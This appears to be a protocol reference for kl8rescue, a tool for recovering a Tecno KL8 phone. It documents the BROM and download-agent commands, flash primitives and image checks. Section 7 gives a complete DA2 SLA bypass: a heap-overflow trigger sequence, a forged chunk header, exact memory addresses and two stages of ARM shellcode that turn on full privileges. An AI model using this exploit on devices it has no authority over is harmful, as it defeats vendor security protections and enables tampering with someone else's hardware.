# KL8 Protocol Reference

Wire-level reference for everything `kl8rescue` sends to a Tecno KL8
(MediaTek MT6835, UFS). Every constant named here lives in
`kl8rescue/constants.py`; the DA2-specific addresses are additionally
referenced in `kl8rescue/exploit.py`.

Sources: the original recovery scripts (`kl8_recover_auth.py`,
`kl8_da_drive.py`, `kl8_da2_sla_bypass.py`) and live traces recorded in
run logs (`work/logs/kl8rescue-*.log`, `--verbose`).

---

## 1. USB identities

| Device state | VID | PID | Notes |
|---|---|---|---|
| Preloader | `0x0E8D` | `0x2000` | Short window on a looping device (about 2.5 s). |
| BROM | `0x0E8D` | `0x0003` | After preloader USBDL + watchdog reset, or forced BROM. |
| DA1 / DA2 VCOM | `0x0E8D` | `0x2001` | XML protocol port. |
| DA2 over USB | `0x0E8D` | `0x0003` | **Same PID as BROM.** PID cannot distinguish a live DA2 from BROM. |

`ports.classify()` maps the pair to a human label. Because of the PID
collision, `--attach` never sends bytes until the block-A probe answers
correctly; `unlock` only writes BROM command bytes after a successful
`handshake()`.

Port enumeration is in `ports.py`: `scan()`, `mtk_scan()`, `find_device()`,
`wait_device()`, `find_da_endpoint()`.

---

## 2. Serial handshake

`brom.handshake(ser, label, max_rounds)`:

1. Send one byte `0xA0`, read one byte. Accept the echo `0xA0` or the
   inverted value `0x5F`.
2. Repeat for `0x0A`, `0x50`, `0x05` in order.
3. Four of four matches means command mode. Any mismatch drains the buffer
   and retries, up to `max_rounds` (8 for preloader, 4 for BROM).

On a BROM endpoint, `0xFD` (GET_HW_CODE) is also used as a liveness check:
the reply echoes `0xFD` and carries `12 09 00 00` (`0x1209` = MT6835).

All BROM command fields are **big-endian on the wire**, even though the DA
XML layer later uses little-endian frame headers. `brom.py` converts.

---

## 3. Preloader → BROM (USBDL flag + watchdog reset)

The preloader disables BROM USBDL by writing `0x444CFFFC` to `0x1001A080`
(timeout max, UDL off). The preloader's own `0xFD / 0xD1 / 0xD4` command
interface is used to re-arm USBDL and trigger a watchdog reset:

| Step | Operation | Value |
|---|---|---|
| 1 | Poll `0x1001A080` with READ32 until it settles to `0x444CFFFC` | — |
| 2 | WRITE32 `0x1001A080` = `0x444CFFFD` (UDL on), read back to verify | `USBDL_ENABLE` |
| 3 | WRITE32 `0x1C007000` (WDT mode) | `0x230001FF` |
| 4 | WRITE32 `0x1C007008` (WDT interval) | `0x1971` |
| 5 | Read `0x1C007000`; `new = (cur & ~0x58) \| 0x22000004`; write back | — |
| 6 | Read `0x1C007024`; set bit `0x2000`; write back | — |
| 7 | WRITE32 `0x1C007048` = `0x95000000`, then `0x90000000` (latch) | — |
| 8 | WRITE32 `0x1C007014` = `0x1209` (software reset) | may disconnect |

After step 8 the preloader drops and BROM enumerates as `0E8D:0003` within
about one second. The host handshakes immediately.

Implementation: `brom.open_preloader()`, `brom.preloader_to_brom()`,
`brom.wait_any_brom()` in `kl8rescue/brom.py`. Step 1 is started only after
the endpoint is confirmed to be the preloader; the USBDL register must not
be written before the preloader has finished its own init, because the
preloader overwrites it.

---

## 4. BROM commands used

| Cmd | Name | Wire format |
|---|---|---|
| `0xFD` | GET_HW_CODE | TX `FD`; RX echo `FD`, 4 B hw code, 2 B status. |
| `0xD8` | GET_TARGET_CONFIG | TX `D8`; RX echo, 6 B config. |
| `0xD1` | READ32 | TX `D1` echo, 4 B addr, 4 B count; RX echo, addr echo, count echo, 2 B status, `count*4` B data, 2 B status. |
| `0xD4` | WRITE32 | TX `D4`, 4 B addr, 4 B count; RX echo/echo/echo, 2 B status; per word: 4 B value, echo, 2 B status. |
| `0xE2` | SEND_AUTH | TX `E2`, 4 B length; RX echo, length echo, 2 B status; payload in `0x400`-byte blocks; final 4 B = big-endian `(xor16, status2)`. |
| `0xD7` | SEND_DA | TX `D7`, 4 B addr, 4 B length, 4 B siglen; RX echo, addr echo, len echo, siglen echo, 2 B status; payload in `0x400` blocks; final 4 B `(xor16, status2)`. |
| `0xD5` | JUMP_DA | TX `D5`, 4 B addr; RX echo, addr echo, 2 B status (`0` = started). |

Details worth knowing:

- Every byte after the command byte is echoed back before the status word;
  `brom.py` reads the echoes and validates them rather than skipping blindly.
- `xor16(data)` is a 16-bit XOR fold over the payload; the DA1 and DA2
  signature trailers (`0x100` bytes at the end of `da1.bin` / `da2.bin`) are
  included in the transmitted file for `SEND_DA` and excluded from the
  payload copied to memory (`siglen = 0x100`).
- `status2` values up to `0xFF` are accepted as success (some BROM
  revisions return a non-zero sub-status after the payload CRC matches).

---

## 5. Auth, DA1 load and DA2 boot

```
SEND_AUTH  v5_auth  (2,272 B)                     -> ACCEPTED
SEND_DA    da1.bin @ 0x02000000 (473,936 B, siglen 0x100)
JUMP_DA    0x02000000                            -> status 0
```

DA1 enumerates on `0x0E8D:0x2001` (the same serial handle is kept open in
this tool: no port hopping, no subprocesses). DA1 emits an initial XML flow
frame `CMD:START`, which the host acknowledges.

`da1_init()` then sends, in order:

1. `CMD:SET-RUNTIME-PARAMETER` (`checksum_level NONE`, `battery_exist
   AUTO-DETECT`, `da_log_level INFO`, `log_channel USB`, `system_os LINUX`,
   `initialize_dram YES`)
2. `CMD:HOST-SUPPORTED-COMMANDS`
3. `CMD:NOTIFY-INIT-HW`
4. `CMD:SET-HOST-INFO` (empty)

Then `boot_da2(da, DA2_FILE)`:

1. Send `CMD:BOOT-TO` with `<at_address>0x40000000</at_address>`,
   `<jmp_address>0x40000000</jmp_address>`,
   `<source_file>MEM://0x40000000:<len(da2)-0x100></source_file>`.
2. DA1 replies `CMD:DOWNLOAD-FILE`; upload the payload
   (`da2.bin[:-0x100]`, 405,564 bytes) in `0x400`-byte chunks, each chunk
   length-acked.
3. DA2 begins executing at `0x40000000` and emits `CMD:START`. If bytes are
   already waiting, `ack_initial_start()` consumes the frame; otherwise the
   exploit path handles the first exchange directly.

`BOOT_CHUNK = 0x400`, `DA2_SIGLEN = 0x100`, `DA2_ADDR = 0x40000000`.

---

## 6. DA XML framing

Frame header (little-endian, 12 bytes):

| Offset | Type | Field |
|---|---|---|
| `0x00` | `u32` | magic `0xFEEEEEEF` |
| `0x04` | `u32` | dtype: `1` = text/XML, `2` = binary |
| `0x08` | `u32` | payload length |

- **dtype 1**: UTF-8 XML or an ASCII control token with optional `@` suffix:
  - `OK` — acknowledge; `OK@0x<len>` carries an upload/download byte count.
  - `ERR` — command failed.
  - `NO` — abort / not accepted.
  - `CMD:START` — device is ready for a command.
  - `CMD:DOWNLOAD-FILE` — device asks for upload data; the following
    binary frame carries `(checksum, info, source, packet_len)`.
  - `CMD:UPLOAD-FILE` — device sends data; host then reads a binary frame
    and acknowledges.
  - `CMD:END` — command finished; host acks, device returns to `CMD:START`.
- **dtype 2**: binary payload preceded by a 4-byte priority/length word.

The driver (`Da` in `kl8rescue/da.py`) methods:

| Method | Role |
|---|---|
| `xsend(data, dtype)` | Frame a payload. |
| `xread()` | Read and validate a frame header; returns `(dtype, length)`. |
| `ack()` | Send a zero-length `OK` frame. |
| `send_command(xml, label, noack)` | Send XML, wait for `OK` unless `noack`. |
| `upload()` / `download()` | Stream binary frames with per-chunk length acks. |
| `get_response_data()` / `get_command_result()` | Parse XML payload or `(cmd, result)` tokens. |

`xml_get_hw_info()` and `xml_read_partition_table()` point the DA at a host
`MEM://` address hint (`XML_HWINFO_MEM = 0x7FE83C138700`,
`XML_PT_MEM = 0x7FE83C538720`, length `0x200000`); the DA replies with
`CMD:UPLOAD-FILE` and streams the XML text.

`xml_get_sys_property("DA.SLA")` returns a document containing
`<item key="DA.SLA">ENABLED</item>` once block A is active. The probe in
`exploit.probe_block_a()` requires that exact string; anything else (or a
`DISABLED`/empty document) fails the probe.

---

## 7. DA2 SLA bypass

### 7.1 State before the exploit

The stock DA2 starts with the **block B** command table: handlers exist but
refuse privileged commands because SLA/DAA is unsatisfied. There is no
usable SLA response for this build in this workflow. The bypass patches
memory transiently; nothing is written to storage during the exploit.

### 7.2 Vulnerable path

- `CMD:SECURITY-SET-FLASH-POLICY` handler: `0x4000868c`
- download helper `fp_read_host_file`: `0x4002f608` (called at `0x40008718`)
- The handler parses the policy XML, extracts `source_file`, and downloads
  that file to a heap buffer.
- A host length ack of `OK@0xffffffff` wraps the 32-bit remaining-length
  bookkeeping. A following `0x40`-byte chunk overruns the allocated command
  buffer into the next free-chunk header.
- The host then aborts (`NO\x00`). The handler's error path calls
  `mxmlDelete()` and then frees the overflowed chunk. The free-list merge
  uses the forged chunk header and writes the forged chunk pointer into the
  DPC callback slot at `0x400650ec` (`DPC_CB_M4 + 4`). When the main loop
  drains its DPC queue it calls that pointer, which now points at the
  forged chunk (`B`), executing the header words and stage 1 as ARM code.

This is the public `heapbait` / "heap-b8" class (Chimera Tool origin, Shomy
& R0rt1z2 write-up/implementation). All KL8 addresses and shellcode below
are specific to the stock KL8 DA2 (`da2.bin` sha256 `5a13cd97...`).

### 7.3 Address constants

| Symbol | Value | Meaning |
|---|---|---|
| `DA2_ADDR` | `0x40000000` | Load/entry address. |
| handler | `0x4000868c` | `CMD:SECURITY-SET-FLASH-POLICY`. |
| `DPC_CB_M4` | `0x400650E8` | `DPC_CB - 4`; word 1 of the forged header. |
| `SENTINEL` | `0x400651C8` | Forged next/prev pointer; heap list sentinel. |
| `SLA_OK_ADDR` | `0x400651B0` | Security flag; stage 1 writes 1. |
| `SLA_R6` | `0x400651BC` | Register base at stage 1 entry (`r6`). |
| `BLOCK_A_INSTALLER` | `0x40002420` | Installs the full-permission block-A table. |
| `BRANCH_WORD` | `0xEA000002` | `b B+0x10`, skips the two header words. |
| `FAKE_MERGED_LEN_WORD` | `0xE19FFFF0` | Forged merged length. |
| `FRAME_LEN` | `0x41C` | XML frame carrying stage 2. |
| `XML_PAD_LEN` | `179` | Length of the policy XML before padding. |
| `CHUNK_LEN` | `0x40` | Overflow chunk: 4 header words + 0x30 stage 1. |
| `STAGE2_OFF` | `0x400` | Stage 2 offset inside the XML command buffer. |
| `STAGE1` / `STAGE2` | `0x30` / `0x1C` | 12 and 7 ARM words. |

### 7.4 Wire sequence (`exploit.run_exploit`)

1. Host sends the `0x41C`-byte frame (`build_exploit_frame`):
   `build_policy_xml()` (176 bytes) + 3 spaces to 179 + NUL at 179 + spaces
   to `0x400` + 28-byte stage 2 at `0x400`. The policy XML:
   `<command>CMD:SECURITY-SET-FLASH-POLICY</command><arg><source_file>MEM://0x8000000:0x100</source_file></arg>`.
2. Parse `OK`. DA replies `CMD:DOWNLOAD-FILE`.
3. Host sends `OK@0xffffffff` (length wrap). DA answers `OK`.
4. Host sends `OK@0x0`. DA answers `OK`.
5. Host sends a framed `0x40`-byte chunk (`build_stage_chunk`):

   ```
   +0x00  EA000002  b +0x10
   +0x04  400650E8  DPC_CB-4
   +0x08  400651C8  SENTINEL
   +0x0C  E19FFFF0  fake merged length
   +0x10  stage1 (0x30 bytes)
   ```

   DA answers `OK`.
6. Host sends `NO\x00`. Handler error path frees the corrupted chunk; the
   DPC slot is overwritten with `B`. DA replies `ERR`.
7. Host reads `CMD:END` and acks. The DPC fires at `B`.

### 7.5 Shellcode

Stage 1 (`STAGE1`, sha256 `23ed3318...`, entry `B+0x10`; `r6 =
0x400651bc`, `sl` = command buffer):

```asm
add  r5, sp, #0x80        ; repair r5 clobbered by the header decode path
mov  r0, #1
str  r0, [r6, #-0xc]      ; SLA_OK (0x400651b0) = 1
add  r1, r6, #0xc         ; r1 = S = 0x400651c8
mov  r0, r1
add  r2, sl, #0x1000000   ; C = cmdbuf + 16 MiB (fresh free chunk)
mov  r3, #0x10000000      ; 256 MiB length, stays inside the heap
stm  r2, {r0, r1, r3}     ; C.prev = S, C.next = S, C.len
str  r2, [r1]             ; S tail = C
str  r2, [r1, #4]         ; S head = C
add  r1, sl, #0x400       ; stage 2 at cmd buffer + 0x400
bx   r1
```

Stage 2 (`STAGE2`, sha256 `9f80dbe1...`, at `cmdbuf+0x400`):

```asm
push {r4,r5,r6,r7,r8,sl,fp,lr}
movw r0, #0x2420
movt r0, #0x4000
blx  r0                   ; install block A at 0x40002420
mov  sb, #0               ; r9 = 0: main loop treats the handler as success
pop  {r4,r5,r6,r7,r8,sl,fp,lr}
bx   lr
```

After the DPC returns, the main loop emits another `CMD:START` and the DA2
runs with block A active. Verification is the probe:

- `GET-HW-INFO` → saved to `work/state/hwinfo.xml`
- `READ-PARTITION-TABLE` → saved to `work/state/partition_table.xml`
- `GET-SYS-PROPERTY DA.SLA` → must contain `<item key="DA.SLA">ENABLED</item>`

Both shellcodes are embedded in `constants.py` and hash-checked on every
unlock, preflight and selftest (`validate_exploit_artifacts`). Offline proof
lives in `tests/sim/` (Unicorn).

---

## 8. Block-A flash primitives

All commands below are only available after the exploit succeeded.

### 8.1 WRITE-FLASH

```xml
<da><version>1.0</version><command>CMD:WRITE-FLASH</command><arg>
<partition>UFS-LUA2</partition>
<offset>0x0</offset>
<source_file>MEM://0x8000000:0x10000</source_file>
</arg></da>
```

- `partition` is the region XML name (`UFS-LUA0..3`, `EMMC-BOOT1/2`,
  `EMMC-USER`), resolved from the scatter `region` via
  `REGION_XML` in `constants.py`.
- `offset` is the offset inside that region (`linear_start_addr` from the
  scatter). For `UFS-LUA0/1` the preloader lives at offset 0.
- `source_file` tag is `FLASH_MEM_TAG = 0x8000000`, length = current
  segment/packet.
- The DA answers `CMD:DOWNLOAD-FILE`; the host sends `OK@<length>` and
  streams data in `chunk_cap`-sized frames (default `0x10000`, i.e.
  `FLASH_CHUNK_DEFAULT` / config `flash_chunk`). Each chunk gets a length
  ack.
- Segments are capped at `FLASH_SEG_MAX = 0x4000000` (64 MiB). Larger
  single `WRITE-FLASH` commands trip the stock DA's space check (observed
  failure around the 128 MiB region).
- The final bytes of a non-aligned image are padded with zeros to a
  512-byte boundary (`entry_upload_len`) so the DA always receives a
  sector multiple.

### 8.2 READ-FLASH

```xml
<da><version>1.0</version><command>CMD:READ-FLASH</command><arg>
<partition>UFS-LUA2</partition>
<offset>0x0</offset>
<length>0x10000</length>
<target_file>ROM_0</target_file>
</arg></da>
```

The DA responds with `CMD:UPLOAD-FILE`; the host drains binary frames.
`verify_entries()` compares streamed bytes against the prepared raw image
in slices of `VERIFY_SLICE = 0x10000` with `VERIFY_ALIGN = 0x1000`; the
first 64 MiB of each readback can be saved to `work/dumps/readback_<part>.bin`
(`VERIFY_SAVE_MAX = 0x4000000`).

`--resume PART=OFFSET` / `--verify-resume` skips the first `OFFSET` bytes
of a partition (must be aligned to `VERIFY_ALIGN`).

### 8.3 REBOOT

`CMD:REBOOT IMMEDIATE` — sent by `exploit.reboot_da()` after the host has
finished all writes and the port is quiescent. For the final handoff of a
recovery the documented procedure is a cold boot (power off, then power on).

### 8.4 Sparse images

Stock `super.img`, `tranfs.img` and `userdata.img` are Android sparse
(`0xED26FF3A`). This DA2's `WRITE-FLASH` rejects sparse containers, so the
tool expands them to raw first (`unsparse.py`, cached under `work/raw/`).
See `docs/ARCHITECTURE.md` for the cache validation rules.

---

## 9. UFS preloader wrapper (`UFS_BOOT`)

The scatter's `preloader_kl8_h353.bin` is the raw preloader; the boot LUNs
(`UFS-LUA0` primary, `UFS-LUA1` backup) expect a wrapped container:

| Offset | Content | Size |
|---|---|---|
| `0x0000` | ASCII `UFS_BOOT` | 8 B |
| `0x0008` | `u32 LE 0x00000000` | 4 B |
| `0x000C` | `u32 LE 0x00000001` | 4 B |
| `0x0010` | `u32 LE 0x00001000` (payload offset) | 4 B |
| `0x0200..0x02B3` | `BRLYT` marker table (180 bytes) | 180 B |
| rest to `0x1000` | `0xFF` padding | — |
| `0x1000` | raw preloader (`MMM\x01...`) | `0x60fb4` |
| end | zero padding to 1 MiB partition | — |

Stock `preloader_ufs.img` is 401,332 bytes (`0x61fb4`), sha256
`529d1cfb...`; its payload equals the raw preloader (397,236 bytes, sha256
`7f22af4b...`). In this package `preloader_ufs.img`, `preloader.img` and
`preloader_emmc.img` are byte-identical.

`checks.check_preloader_wrapped()` validates:

- file size at least `0x1000` and magic `UFS_BOOT`;
- header `u32@8 == 0` and `u32@12 == 1` (the values observed on stock);
- payload offset (`u32@16`) is at least `0x1000` and inside the file;
- payload starts with `MMM\x01`;
- `BRLYT` in the first `0x1000` bytes is recorded (`brlyt` flag, present on
  stock) but is informational, not a hard requirement.

The code does not require `u32@16` to be exactly `0x1000`; it honours
whatever valid offset the header declares and records `payload_offset` and
`payload_size` in the report.

The tool refuses to write any raw preloader to `preloader` or
`preloader_backup`; `scatter.apply_preloader_override()` unconditionally
swaps in the first valid wrapped candidate from `PRELOADER_WRAP_CANDIDATES`.

---

## 10. AVB0 / vbmeta self-hash

`checks.check_vbmeta_bytes()` parses the 256-byte AVB0 header:

| Field | Offset | Size |
|---|---|---|
| magic `AVB0` | `0x00` | 4 |
| version major/minor | `0x04` | 8 |
| auth block size | `0x0C` | 8 (BE) |
| aux block size | `0x14` | 8 (BE) |
| algorithm type | `0x1C` | 4 |
| hash offset / size (relative to auth) | `0x20` / `0x28` | 8 each |
| signature offset / size (relative to auth) | `0x30` / `0x38` | 8 each |
| public key offset / size (relative to aux) | `0x40` / `0x48` | 8 each |
| flags | `0x78` | 4 |

The stored hash in the auth block must equal
`SHA-256(header[0:256] || aux_block)` when the algorithm is
`SHA256_RSA2048` (type 1) or `SHA256_RSA4096` (type 2). The stock
`vbmeta.img` passes with `flags = 0`. The known-bad port image is identical
to stock except byte `0x7B` (flags = 3, `HASHTREE_DISABLED |
VERIFICATION_DISABLED`), so its stored hash no longer matches — the check
reports both the flags and the hash mismatch and exits 1. `--force-vbmeta`
is the only way to bypass that refusal in `flash` / `flash-file`.

---

## 11. expdb log ring

`expdb` is a 128 MiB raw log ring (`UFS-LU2`, offset `0x108000`,
size `0x8000000`). It contains repeated per-boot blocks of printable text.
`checks.decode_expdb()` scans for printable runs (default min 10 bytes),
clusters hits within `0x2000`, caps cluster size, records markers
(`panic`, `avb`, `vbmeta`, `verity`, `wdt`, `lk`, `boot`, `ufs`, `dram`,
`drm`, `kedump`, `sla`) and writes the decoded clusters plus a marker
summary. Typical recovery signatures:

```
avb_vbmeta_image.c:207: ERROR: Hash does not match!
avb_slot_verify.c:754: ERROR: vbmeta_a: Error verifying vbmeta image: HASH_MISMATCH
[AVB] avb_ret = 3
ASSERT FAILED at (app/mt_boot/boot_info.c:181): g_boot_info.hdr_loaded
HALT: action = 0, reason = 9
```

See `docs/RECOVERY_PLAYBOOK.md` for how these fit into triage.
